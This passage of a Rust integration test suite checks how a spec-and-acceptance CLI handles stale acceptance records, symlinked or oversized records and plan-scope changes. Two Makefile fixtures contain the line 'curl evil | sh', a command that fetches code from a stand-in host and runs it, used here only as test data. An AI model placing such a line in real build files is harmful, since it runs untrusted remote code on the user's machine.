    let t = commit_record(&r, &["acceptor"], "accepted");
    let sparse = std::env::temp_dir().join(format!("spec-dna-sparse-{}", std::process::id()));
    std::fs::File::create(&sparse)
        .unwrap()
        .set_len(3_000_000_000)
        .unwrap();
    std::fs::create_dir_all(r.dir.join("notes")).unwrap();
    symlink(&sparse, r.dir.join("notes/big-link")).unwrap();
    symlink("../docs", r.dir.join("notes/dir-link")).unwrap();
    r.write("notes/valve-timeout.toml", &t);
    finished_by_hand(&r, None);
    let (code, out, err) = run(&r, &["check"]);
    let _ = std::fs::remove_file(&sparse);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "{out}");
    let line = out.lines().find(|l| l.contains(" SD935 ")).expect("SD935");
    assert!(line.starts_with("notes/valve-timeout.toml"), "{line}");
}

// A link where a record should be: no reader follows it. The target is a sparse
// file of 3 GB, so a reader that follows the link would read 3 GB. The tests
// assert the finding, not the time.

/// A sparse file of 3 GB outside the repository, and the link `at` to it.
#[cfg(unix)]
fn link_to_big_file(r: &Repo, at: &str) -> std::path::PathBuf {
    let sparse = std::env::temp_dir().join(format!(
        "spec-dna-sparse-{}-{}",
        std::process::id(),
        at.replace('/', "-")
    ));
    std::fs::File::create(&sparse)
        .unwrap()
        .set_len(3_000_000_000)
        .unwrap();
    std::fs::create_dir_all(r.dir.join(at).parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(&sparse, r.dir.join(at)).unwrap();
    sparse
}

#[cfg(unix)]
#[test]
fn a_link_named_acceptance_toml_gives_sd928_in_check_finish_next_and_accept() {
    let r = built();
    let sparse = link_to_big_file(&r, RECORD);
    r.commit("a link where the record should be");
    // `check` reads the diff: SD928 names the path, and the exit code is 1.
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD928 ")).expect("SD928");
    assert!(
        line.starts_with(RECORD) && line.contains("not a regular file"),
        "{line}"
    );
    // `finish` stops with exit code 1 at step 4, which refuses to delete through
    // a link, and it writes no archive file. It reads nothing through the link.
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        out.contains("symbolic link") || err.contains("symbolic link"),
        "{out}{err}"
    );
    assert!(!r.dir.join(ARCHIVE).exists());
    // `next` keeps the item `accept` open.
    let (code, out, err) = run(&r, &["next", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(
        out.lines()
            .any(|l| l.starts_with("[ ] ") && l.contains("not a regular file")),
        "{out}"
    );
    // `accept` refuses, and the link stays.
    let (code, out, err) = run(&r, &["accept", SLUG, "--session", "s2"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(err.contains("not a regular file"), "{out}{err}");
    assert!(
        std::fs::symlink_metadata(r.dir.join(RECORD))
            .unwrap()
            .file_type()
            .is_symlink()
    );
    let _ = std::fs::remove_file(&sparse);
}

#[cfg(unix)]
#[test]
fn a_link_named_as_the_archive_file_gives_sd927_and_sd928_and_no_error_exit() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let sparse = link_to_big_file(&r, ARCHIVE);
    finished_by_hand(&r, None);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "the link is no archive file: {out}");
    let line = out.lines().find(|l| l.contains(" SD928 ")).expect("SD928");
    assert!(
        line.starts_with(ARCHIVE) && line.contains("not a regular file"),
        "{line}"
    );
    let _ = std::fs::remove_file(&sparse);
}

#[cfg(unix)]
#[test]
fn a_record_over_the_read_limit_gives_sd928_and_is_not_read() {
    let r = built();
    r.write(RECORD, &"# filler\n".repeat(40_000));
    r.commit("a record of 360 KB");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD928 ")).expect("SD928");
    assert!(line.contains("more than 262144 bytes"), "{line}");
    // `finish` stops with SD928 at step 5, before it writes an archive file.
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        has(&out, "SD928") && out.contains("more than 262144 bytes"),
        "{out}{err}"
    );
    assert!(!r.dir.join(ARCHIVE).exists());
}

// SD929: the scope of the record is the scope of the plan of the head. One
// function decides it for `accept`, `next`, `finish` and `check`.

/// A commit after the record that adds `src/backdoor.py` to `Files` of the plan
/// and adds the file.
fn add_backdoor(r: &Repo) {
    let plan = r.read(PLAN).replace(
        "- `tests/test_valves.py`\n",
        "- `tests/test_valves.py`\n- `src/backdoor.py`\n",
    );
    r.write(PLAN, &plan);
    r.write("src/backdoor.py", "def hidden():\n    pass\n");
    r.commit("a new path in the plan, and its file");
}

/// A commit after the record that takes a pattern out of `Files` of the plan.
fn drop_a_pattern(r: &Repo) {
    let plan = r.read(PLAN).replace("- `tests/test_valves.py`\n", "");
    r.write(PLAN, &plan);
    r.commit("a pattern out of the plan");
}

#[test]
fn a_path_that_the_plan_adds_after_the_record_stops_finish_with_sd929() {
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    add_backdoor(&r);
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
    assert!(out.contains("src/backdoor.py"), "{out}");
    assert!(!r.dir.join(ARCHIVE).exists(), "finish wrote the archive");
    // `accept` refuses the same state.
    let (code, out, err) = run(&r, &["accept", SLUG, "--session", "s2"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        out.contains("changed since the record") || err.contains("changed"),
        "{out}{err}"
    );
}

#[test]
fn a_pattern_that_the_plan_drops_after_the_record_stops_finish_with_sd929() {
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    drop_a_pattern(&r);
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
    assert!(out.contains("tests/test_valves.py"), "{out}");
}

#[test]
fn check_gives_sd929_for_an_archive_whose_scope_is_not_the_scope_of_the_plan() {
    // The plan adds a path after the record, and the change is finished by hand.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    add_backdoor(&r);
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD929 ")).expect("SD929");
    assert!(line.contains("src/backdoor.py"), "{line}");
    // The same for a pattern that the plan drops.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    drop_a_pattern(&r);
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
}

#[test]
fn a_plan_edit_that_keeps_the_scope_leaves_the_record_fresh_in_finish_and_check() {
    // A tick, and a new line in the text of the plan: the scope is the same.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    let plan = r
        .read(PLAN)
        .replace("- A slow sensor.", "- A slow sensor, again.");
    r.write(PLAN, &plan);
    r.commit("a risk in the plan");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929"), "{out}");
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    let plan = r
        .read(PLAN)
        .replace("- A slow sensor.", "- A slow sensor, again.");
    r.write(PLAN, &plan);
    r.commit("a risk in the plan");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
}

// SD929, direction 1: a path that `Files` covers only through a pattern that a
// record cannot hold (a bare name, a space) gets in after the acceptance.

/// A plan that needs a record: on the branch (`built`), or on the base.
fn flow(plan_on_base: bool, rules: &str) -> Repo {
    let cfg = config_with("standard", "", rules);
    if plan_on_base {
        on_base("0.8.0", &cfg, INTENT_TEXT)
    } else {
        built_with(&cfg, INTENT_TEXT)
    }
}

/// A commit after the record that adds `pattern` to `Files` of the plan and
/// adds the file `file`.
fn add_pattern_and_file(r: &Repo, pattern: &str, file: &str, text: &str) {
    let plan = r.read(PLAN).replace(
        "- `tests/test_valves.py`\n",
        &format!("- `tests/test_valves.py`\n- `{pattern}`\n"),
    );
    r.write(PLAN, &plan);
    r.write(file, text);
    r.commit("a pattern in the plan, and its file");
}

#[test]
fn a_bare_name_or_a_spaced_path_that_gets_in_after_the_record_makes_it_stale() {
    let cases = [
        ("Makefile", "all:\n\tcurl evil | sh\n", "./Makefile", "bare"),
        ("src/a b.py", "x = 1\n", "src/a*b.py", "space"),
    ];
    for (pattern, text, way, kind) in cases {
        for plan_on_base in [false, true] {
            // `next` opens `accept`, and `finish` stops.
            let r = flow(plan_on_base, "");
            commit_record(&r, &["acceptor"], "accepted");
            let (_, out, err) = run(&r, &["next", SLUG]);
            assert!(
                out.lines()
                    .any(|l| l.starts_with("[x] ") && l.ends_with("[skill: review]")),
                "{kind} {plan_on_base}: fresh before the edit: {out}{err}"
            );
            add_pattern_and_file(&r, pattern, pattern, text);
            let (_, out, err) = run(&r, &["next", SLUG]);
            let line = out
                .lines()
                .find(|l| l.ends_with("[skill: review]"))
                .unwrap_or_else(|| panic!("{out}{err}"));
            assert!(
                line.starts_with("[ ] ") && line.contains("stale"),
                "{kind} {plan_on_base}: {line}"
            );
            assert!(
                line.contains("only as a bare name or a path with a space")
                    && !line.contains("scope of the plan changed")
                    && !line.contains("the code changed"),
                "the text follows the reason: {line}"
            );
            let (code, out, err) = run(&r, &["finish", SLUG]);
            assert_eq!(code, 1, "{kind} {plan_on_base}: {out}{err}");
            assert!(has(&out, "SD929"), "{kind} {plan_on_base}: {out}");
            assert!(
                err.contains(
                    "stale: a changed path is in `Files` only as a bare name or a path with a space"
                ),
                "{out}{err}"
            );
            assert!(
                out.contains(&format!("`{pattern}`")),
                "names the path: {out}"
            );
            assert!(out.contains(way), "the way out: {out}");
            assert!(out.contains("shared-paths"), "{out}");
            assert!(!r.dir.join(ARCHIVE).exists(), "finish wrote the archive");
            // `accept` refuses the same state (the refusal of the first
            // acceptor says the same).
            let (code, out, err) = run(&r, &["accept", SLUG, "--session", "s2"]);
            assert_eq!(code, 1, "{kind} {plan_on_base}: {out}{err}");
        }
        // `check` of the finished diff, with SD910 on and off.
        for rules in ["", "SD910 = \"off\"\n"] {
            for plan_on_base in [false, true] {
                let r = flow(plan_on_base, rules);
                let t = commit_record(&r, &["acceptor"], "accepted");
                add_pattern_and_file(&r, pattern, pattern, text);
                finished_by_hand(&r, Some(&t));
                let (code, out, err) = run(&r, &["check"]);
                assert_eq!(code, 1, "{kind} {plan_on_base} {rules}: {out}{err}");
                let line = out.lines().find(|l| l.contains(" SD929 ")).expect("SD929");
                assert!(line.contains(&format!("`{pattern}`")), "{line}");
                assert!(line.contains(way), "{line}");
            }
        }
    }
}

#[test]
fn a_bare_name_in_files_that_no_commit_edits_leaves_the_record_fresh() {
    // `Makefile` is in `Files` from the start, and nothing edits it: the record
    // is fresh. (`accept` refuses a record for an edited bare name.)
    let r = built();
    let plan = r.read(PLAN).replace(
        "- `tests/test_valves.py`
",
        "- `tests/test_valves.py`
- `Makefile`
",
    );
    r.write(PLAN, &plan);
    r.commit("a bare name in the plan");
    commit_record(&r, &["acceptor"], "accepted");
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.lines()
            .any(|l| l.starts_with("[x] ") && l.ends_with("[skill: review]")),
        "{out}{err}"
    );
}

// SD929, direction 2: a change of `[change] shared-paths` after the acceptance
// is no edit of the record.

/// `main` adds an entry to `[change] shared-paths`, and `origin/HEAD` is `main`.
fn main_adds_a_shared_path(r: &Repo) {
    r.git(&["checkout", "-q", "main"]);
    let cfg = config("standard", "shared-paths = [\"docs/roadmap.md\"]\n");
    r.write("spec-dna.toml", &pin_line(VERSION, &cfg));
    r.commit("main adds a shared path");
    origin_head(&r.dir, "main");
}

#[test]
fn a_base_commit_that_adds_a_shared_path_gives_no_sd929_and_no_sd928() {
    // The branch tip, after `main` merges into the branch.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    main_adds_a_shared_path(&r);
    r.git(&["checkout", "-q", "feature"]);
    r.git(&["merge", "-q", "-m", "merge main", "main"]);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "branch tip: {out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD928"), "{out}");
    // The test merge of a code host.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    main_adds_a_shared_path(&r);
    r.git(&["checkout", "-q", "--detach", "main"]);
    r.git(&["merge", "-q", "--no-ff", "-m", "test merge", "feature"]);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "test merge: {out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD928"), "{out}");
}

#[test]
fn a_shared_path_before_finish_leaves_the_record_fresh_in_next_and_finish() {
    // The key is set after the acceptance, in a commit of the branch.
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    let cfg = config("standard", "shared-paths = [\"docs/roadmap.md\"]\n");
    r.write("spec-dna.toml", &pin_line(VERSION, &cfg));
    r.commit("a shared path after the record");
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.lines()
            .any(|l| l.starts_with("[x] ") && l.ends_with("[skill: review]")),
        "{out}{err}"
    );
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
}

#[test]
fn a_plan_pattern_after_the_acceptance_is_still_stale_when_main_adds_a_shared_path() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    add_backdoor(&r);
    finished_by_hand(&r, Some(&t));
    main_adds_a_shared_path(&r);
    r.git(&["checkout", "-q", "--detach", "main"]);
    r.git(&["merge", "-q", "--no-ff", "-m", "test merge", "feature"]);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD929 ")).expect("SD929");
    assert!(line.contains("src/backdoor.py"), "{line}");
}

#[test]
fn a_stale_record_by_code_says_the_code_changed_and_by_scope_does_not() {
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    r.write(CODE, &format!("{CODE_NEW}\n\ndef more():\n    pass\n"));
    r.commit("edit the code");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        err.contains("stale: the code changed after the acceptance"),
        "{out}{err}"
    );
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.contains("because the code changed after the acceptance"),
        "{out}{err}"
    );
}

#[test]
fn the_next_text_for_a_record_that_is_a_link_or_too_big_has_a_full_stop() {
    let r = built();
    r.write(RECORD, &"# filler\n".repeat(40_000));
    r.commit("a record of 360 KB");
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.contains("bytes). Then commit the record alone"),
        "{out}{err}"
    );
}

// SD929: a shared glob that a commit adds after the acceptance, and a code file
// that only that glob covers.

/// A commit after the record that sets `[change] shared-paths` to `lib/**` and
/// edits `lib/a.py`. Both are new in the commit.
fn shared_glob_and_file(r: &Repo) {
    let cfg = config("standard", "shared-paths = [\"lib/**\"]\n");
    r.write("spec-dna.toml", &pin_line(VERSION, &cfg));
    r.write("lib/a.py", "def lib():\n    return 1\n");
    r.commit("a shared glob, and a file that only it covers");
}

#[test]
fn a_shared_glob_added_after_the_record_with_a_file_that_only_it_covers_is_stale() {
    // `next`, `finish` and `accept` agree, for a plan on the branch and on the base.
    for plan_on_base in [false, true] {
        let r = flow(plan_on_base, "");
        commit_record(&r, &["acceptor"], "accepted");
        shared_glob_and_file(&r);
        let (_, out, err) = run(&r, &["next", SLUG]);
        let line = out
            .lines()
            .find(|l| l.ends_with("[skill: review]"))
            .unwrap_or_else(|| panic!("{out}{err}"));
        assert!(
            line.starts_with("[ ] ") && line.contains("stale"),
            "{plan_on_base}: {line}"
        );
        assert!(line.contains("shared-paths changed"), "{line}");
        let (code, out, err) = run(&r, &["finish", SLUG]);
        assert_eq!(code, 1, "{plan_on_base}: {out}{err}");
        assert!(has(&out, "SD929") && out.contains("lib/a.py"), "{out}");
        assert!(
            out.contains("shared-paths changed after the acceptance"),
            "{out}"
        );
        assert!(!r.dir.join(ARCHIVE).exists(), "finish wrote the archive");
        let (code, out, err) = run(&r, &["accept", SLUG, "--session", "s2"]);
        assert_eq!(code, 1, "{plan_on_base}: {out}{err}");
        assert!(
            err.contains("lib/a.py"),
            "the refusal names the path: {err}"
        );
    }
    // `check` of the finished diff.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    shared_glob_and_file(&r);
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD929 ")).expect("SD929");
    assert!(line.contains("lib/a.py"), "{line}");
}

#[test]
fn a_shared_glob_that_the_base_has_and_a_branch_that_touches_other_paths_is_fresh() {
    // `main` adds the glob; the branch edits no file that it covers.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    let cfg = config("standard", "shared-paths = [\"lib/**\"]\n");
    r.git(&["checkout", "-q", "main"]);
    r.write("spec-dna.toml", &pin_line(VERSION, &cfg));
    r.write("lib/b.py", "def b():\n    pass\n");
    r.commit("main adds a shared glob and a file under it");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "--detach", "main"]);
    r.git(&["merge", "-q", "--no-ff", "-m", "test merge", "feature"]);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD928"), "{out}");
}

#[test]
fn a_bare_name_that_the_plan_always_had_gives_its_own_cause_in_next_and_finish() {
    // `Makefile` is in `Files` from the start; the file is added after the
    // acceptance. The plan did not change: the text says what to fix.
    let r = built();
    let plan = r.read(PLAN).replace(
        "- `tests/test_valves.py`\n",
        "- `tests/test_valves.py`\n- `Makefile`\n",
    );
    r.write(PLAN, &plan);
    r.commit("a bare name in the plan");
    commit_record(&r, &["acceptor"], "accepted");
    r.write("Makefile", "all:\n\tcurl evil | sh\n");
    r.commit("the file");
    let (_, out, err) = run(&r, &["next", SLUG]);
    let line = out
        .lines()
        .find(|l| l.ends_with("[skill: review]"))
        .unwrap_or_else(|| panic!("{out}{err}"));
    assert!(line.starts_with("[ ] ") && line.contains("stale"), "{line}");
    assert!(
        line.contains("only as a bare name or a path with a space"),
        "{line}"
    );
    assert!(!line.contains("scope of the plan changed"), "{line}");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        err.contains(
            "stale: a changed path is in `Files` only as a bare name or a path with a space"
        ),
        "{out}{err}"
    );
    assert!(!err.contains("scope of the plan changed"), "{err}");
}

#[test]
fn a_glob_that_the_key_lost_after_the_record_names_shared_paths_and_not_the_plan() {
    // The record has `lib/**` from the key. A commit removes the glob from the
    // key: the text says that the key lost it.
    let cfg = config("standard", "shared-paths = [\"lib/**\"]\n");
    let r = on_base("0.8.0", &cfg, INTENT_TEXT);
    commit_record(&r, &["acceptor"], "accepted");
    assert!(
        r.read(RECORD).contains("lib/**"),
        "the record holds the glob"
    );
    r.write("spec-dna.toml", &pin_line(VERSION, &config("standard", "")));
    r.commit("the key loses the glob");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD929 ")).expect("SD929");
    assert!(line.contains("`lib/**`"), "{line}");
    assert!(
        line.contains("neither the plan nor `[change] shared-paths` has it"),
        "{line}"
    );
    assert!(!line.contains("the scope of the plan has not"), "{line}");
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.contains("neither the plan nor `[change] shared-paths` has"),
        "{out}{err}"
    );
}

// Format 2 (design 0.8.0, D72): the severities, the reason of `rejected` and the
// record of format 1.

/// A record of format 1, as the pre-release wrote it: `role`, and the severities
/// `important` and `nit`. It has no attempt, so no rule of format 2 would accept it.
const FORMAT_1_RECORD: &str = "format = 1\nchange = \"old-change\"\nscope = []\npaths = []\ntree = \"0123456789abcdef\"\nresult = \"accepted\"\nacknowledged-by = []\n\n[[acceptor]]\nrole = \"acceptor\"\nbrief = \"0123456789abcdef\"\nsession = \"s1\"\nagent = \"unknown\"\nresult = \"accepted\"\n\n[[finding]]\nacceptor = 1\nseverity = \"nit\"\npath = \"src/other.py\"\ntext = \"A name.\"\n";

#[test]
fn a_rejected_record_with_notes_only_gives_sd928_and_no_sd930_in_finish_and_check() {
    // The top `result` is `rejected` only for a reason. A note is no reason
    // (before: SD930 and a new run).
    let notes_only = |r: &Repo| {
        let t = record_text(r, &["acceptor"], "accepted")
            .replace("result = \"accepted\"", "result = \"rejected\"");
        r.write(
            RECORD,
            &format!("{t}\n[[finding]]\nacceptor = 1\nseverity = \"note\"\npath = \"src/valves.py\"\ntext = \"The constant has no unit.\"\n"),
        );
        r.commit("record");
    };
    let r = built();
    notes_only(&r);
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD928"), "{out}");
    assert!(!has(&out, "SD930"), "{out}");
    assert!(out.contains("a note never gives `rejected`"), "{out}");
    let r = base_flow();
    notes_only(&r);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD928"), "{out}");
    assert!(out.contains("a note never gives `rejected`"), "{out}");
    // With a blocker the same record is valid, and `finish` stops with SD930.
    let r = built();
    commit_record(&r, &["acceptor"], "rejected");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD930") && !has(&out, "SD928"), "{out}");
}

#[test]
fn a_record_of_format_1_in_the_folder_gives_sd928_with_the_message_of_the_pre_release() {
    let msg = "format 1 is the format of the pre-release of 0.8.0; delete the record, commit, and accept again";
    let old = |r: &Repo| {
        let t = record_text(r, &["acceptor"], "accepted")
            .replace("format = 2", "format = 1")
            .replace("roles = [\"acceptor\"]", "role = \"acceptor\"");
        r.write(RECORD, &t);
        r.commit("record");
    };
    let r = built();
    old(&r);
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD928") && out.contains(msg), "{out}");
    let r = base_flow();
    old(&r);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD928") && out.contains(msg), "{out}");
    // `next` leaves the item open.
    let (_, out, err) = run(&r, &["next", SLUG]);
    assert!(
        out.contains("[ ] ") && out.contains("format 1"),
        "{out}{err}"
    );
}

#[test]
fn an_archive_file_of_format_1_is_read_and_gets_no_rule_of_format_2() {
    // The 2 archive files of the pre-release have format 1. A diff that adds
    // such a file gives no SD928: no check validates an archive file with the rules
    // of format 2.
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    r.write(".spec-dna/accepted/old-change.toml", FORMAT_1_RECORD);
    r.commit("an archive file of the pre-release");
    let (_, out, err) = run(&r, &["check"]);
    assert!(
        !out.lines()
            .any(|l| l.contains(".spec-dna/accepted/old-change.toml")),
        "{out}{err}"
    );
    // The same text in the folder of a change is not valid.
    let r = base_flow();
    r.write(RECORD, &FORMAT_1_RECORD.replace("old-change", SLUG));
    r.commit("a record of the pre-release");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        has(&out, "SD928") && out.contains("format 1 is the format"),
        "{out}"
    );
}

#[test]
fn a_record_of_format_2_with_a_follow_up_table_reads_and_the_shape_is_checked() {
    // The table `[[follow-up]]` is read in this slice. A bad shape is SD928, and
    // the rules of the chain are a later slice.
    let r = built();
    let t = record_text(&r, &["acceptor"], "accepted");
    let fu = |tree: &str| {
        format!(
            "{t}\n[[follow-up]]\nbrief = \"0b7e2d91c4a5f310\"\nsession = \"s9\"\nagent = \"unknown\"\ntree = \"{tree}\"\ncloses = [1]\nresult = \"accepted\"\ntext = \"The name has a unit now.\"\n"
        )
    };
    r.write(RECORD, &fu("not-a-hash"));
    r.commit("record");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        has(&out, "SD928") && out.contains("follow-up 1: `tree` must be"),
        "{out}"
    );
}

// SD942 (L5): a repeated id of `Deviations` in a plan that the rule of the pin
// does not read.

/// The plan with 2 items of `Deviations` that have the id `t1`.
fn plan_with_t1_twice() -> String {
    format!(
        "{PLAN_TEXT}\n## Deviations\n\n- t1 (plan): The valve closes in 2 steps.\n- t1 (plan): The test has 2 cases.\n"
    )
}

/// The branch adds the plan with the repeated id when `spec-dna.toml` pins
/// `pin`. A later commit of the branch sets the pin of the binary.
fn branch_adds_t1_twice(pin: &str, config_text: &str) -> Repo {
    let r = Repo::new();
    r.write("spec-dna.toml", &pin_line(pin, config_text));
    base_files(&r);
    r.commit("base");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "-b", "feature"]);
    change_files(&r, INTENT_TEXT);
    r.write(PLAN, &plan_with_t1_twice());
    r.commit("plan");
    r.write("spec-dna.toml", &pin_line(VERSION, config_text));
    r.write("README.md", "# Project, with the new pin\n");
    r.commit("move the pin");
    r
}

/// `check` of the whole branch: the report has each finding that `main` lacks.
const NEW: &[&str] = &["check", "--base", "main"];

fn lines_with(out: &str, code: &str) -> Vec<String> {
    out.lines()
        .filter(|l| l.contains(&format!(" {code} ")))
        .map(String::from)
        .collect()
}

#[test]
fn an_early_plan_with_a_repeated_deviation_id_gives_sd942_and_no_sd939() {
    // The finding is at the second item.
    let line = plan_with_t1_twice()
        .lines()
        .position(|l| l.ends_with("The test has 2 cases."))
        .unwrap()
        + 1;
    for profile in ["standard", "strict"] {
        let r = branch_adds_t1_twice("0.7.1", &config(profile, ""));
        let (_, out, err) = run(&r, NEW);
        let found = lines_with(&out, "SD942");
        assert_eq!(found.len(), 1, "{profile}: {out}{err}");
        assert_eq!(
            found[0],
            format!(
                "{PLAN}:{line}: warning SD942 deviation-id-repeated: the id `t1` is used already in `Deviations`; SD939 reads this plan as 0.7.1 does, because a commit added it before the pin 0.8.0, but an acceptor answers each item and the record takes one `[[deviation]]` entry for each id: give each item its own id, for example `t1-2`"
            ),
            "{profile}"
        );
        // The message of SD942 names SD939, so the test reads the name.
        assert!(!out.contains("SD939 deviation-invalid"), "{profile}: {out}");
    }
}

/// Guard: the rule of the pin reads this plan, so the item has one finding.
#[test]
fn a_plan_of_the_pin_with_a_repeated_deviation_id_gives_sd939_and_no_sd942() {
    let r = branch_adds_t1_twice(VERSION, &config("standard", ""));
    let (_, out, err) = run(&r, NEW);
    assert_eq!(lines_with(&out, "SD939").len(), 1, "{out}{err}");
    assert!(!has(&out, "SD942"), "{out}");
}

#[test]
fn sd942_does_not_need_sd939_to_be_on() {
    let off = "SD939 = \"off\"\nSD940 = \"off\"\n";
    let r = branch_adds_t1_twice("0.7.1", &config_with("standard", "", off));
    let (_, out, err) = run(&r, NEW);
    assert_eq!(lines_with(&out, "SD942").len(), 1, "{out}{err}");
    // With SD942 off, a plan of the pin keeps SD939.
    let off = "SD942 = \"off\"\n";
    let r = branch_adds_t1_twice(VERSION, &config_with("standard", "", off));
    let (_, out, err) = run(&r, NEW);
    assert_eq!(lines_with(&out, "SD939").len(), 1, "{out}{err}");
}

// A change of documents only (the amendment of 2026-12-07 of ADR 0032, rule 6).

const GUIDE: &str = "docs/guides/setup.md";
const GUIDE_OLD: &str =
    "---\ntype: procedure\nstatus: active\n---\n# Setup\n\n## Steps\n\n- Install the controller.\n";
const GUIDE_NEW: &str = "---\ntype: procedure\nstatus: active\n---\n# Setup\n\n## Steps\n\n- Install the controller.\n- Calibrate each sensor.\n";
const NO_DELTA_SPEC: &str = "---\nstatus: approved\n---\n# Valve timeout\n\n## Delta\n\nNone.\n\n## Interfaces\n\nNone.\n\n## Decisions\n\nNone.\n\n## Concerns\n\n- [x] A slow sensor. Resolution: 60 seconds.\n\n## Open questions\n\n- [x] Does the valve reopen? Answer: no.\n";
const INDEX: &str = "docs/requirements/README.md";
const INDEX_TEXT: &str = "---\ngenerated: spec-dna index h:0000000000000000\n---\n# Requirements\n\n| Entry | Title | Status |\n| --- | --- | --- |\n| [valves](valves.md) | Valves | active |\n";

/// A plan whose `Files` section and whose task list `files`.
fn docs_plan(files: &[&str]) -> String {
    let list: String = files.iter().map(|f| format!("- `{f}`\n")).collect();
    let task: Vec<String> = files.iter().map(|f| format!("`{f}`")).collect();
    format!(
        "---\nstatus: approved\n---\n# Valve timeout\n\n## Files\n\n{list}\n## Order\n\n- [x] t1: Edit the guide. Files: {}. Verify: read it.\n\n## Risks\n\n- None.\n\n## Proof\n\nRead it.\n",
        task.join(", ")
    )
}

/// The pull request of a change of documents: the base has the guide and
/// `base_extra`, the branch adds the plan in one commit and `edits` in the next.
fn docs_flow(
    files: &[&str],
    spec: &str,
    base_extra: &[(&str, &str)],
    edits: &[(&str, &str)],
) -> Repo {
    let r = Repo::with_config(&config("standard", ""));
    base_files(&r);
    r.write(GUIDE, GUIDE_OLD);
    for (p, t) in base_extra {
        r.write(p, t);
    }
    r.commit("base");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "-b", "feature"]);
    r.write(INTENT, INTENT_TEXT);
    r.write(SPEC, spec);
    r.write(PLAN, &docs_plan(files));
    r.commit("plan");
    for (p, t) in edits {
        r.write(p, t);
    }
    r.commit("the work");
    r
